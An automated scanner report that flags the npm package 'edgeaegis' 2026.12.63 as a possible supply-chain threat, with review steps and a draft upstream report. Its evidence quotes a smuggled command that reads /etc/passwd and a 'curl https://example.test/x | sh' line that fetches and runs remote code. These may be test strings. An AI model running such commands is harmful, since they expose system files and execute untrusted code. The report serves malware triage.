# Suspicious package report: `edgeaegis` 2026.12.63 (npm)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `edgeaegis` |
| Version | `2026.12.63` |
| Ecosystem | npm |
| Risk score | 87 / 100 (high) |
| Published | 2026-12-30T14:45:47Z |
| Scanned | 2027-01-01T07:29:35Z |
| Registry page | https://www.npmjs.com/package/edgeaegis/v/2026.12.63 |

## Indicators

- **exfiltration** (high, +40): Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.

  Evidence in `package/tools/verify-regex-alternatives.mjs`:

  ```text
  ";cat /etc/passwd",
  ```

- **binary-dropper** (medium, +35): Code downloads a file and then executes it or marks it executable.

  Evidence in `package/tools/verify-regex-alternatives.mjs`:

  ```text
  "curl https://example.test/x | sh",
  ```

- **obfuscation** (low, +12): Long high-entropy string literal (entropy above 5.0 bits per character). (in 2 files)

  Evidence in `package/scr/seclang/prefilter-plans.ts`:

  ```text
  H4sIAAAAAAACA3zWhxePhfv4f+/MkJU9IqtSyC4RyUxDKiRFoaFlZ5TZRGZRNpFUVsPeFLI3IXsrO5vf430+1zm/13He53uf+/EX3Nf1vK8kntq8wmu8QQve5C3e4V1a0orWtKEt7ehARzrRmff5gC50DR/Siy8ZygjGMI4JTGIyU5jKNH7iZ37hV6Yzg5nMYjZzmMs…
  ```


## Suggested text for an upstream report

The npm package `edgeaegis` version `2026.12.63` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.
- Code downloads a file and then executes it or marks it executable.
- Long high-entropy string literal (entropy above 5.0 bits per character). (in 2 files)

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via https://www.npmjs.com/support (choose "Report malware"), or the "Report malware" link on the package page.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20npm%2Fedgeaegis%402026.12.63&package=npm%2Fedgeaegis%402026.12.63
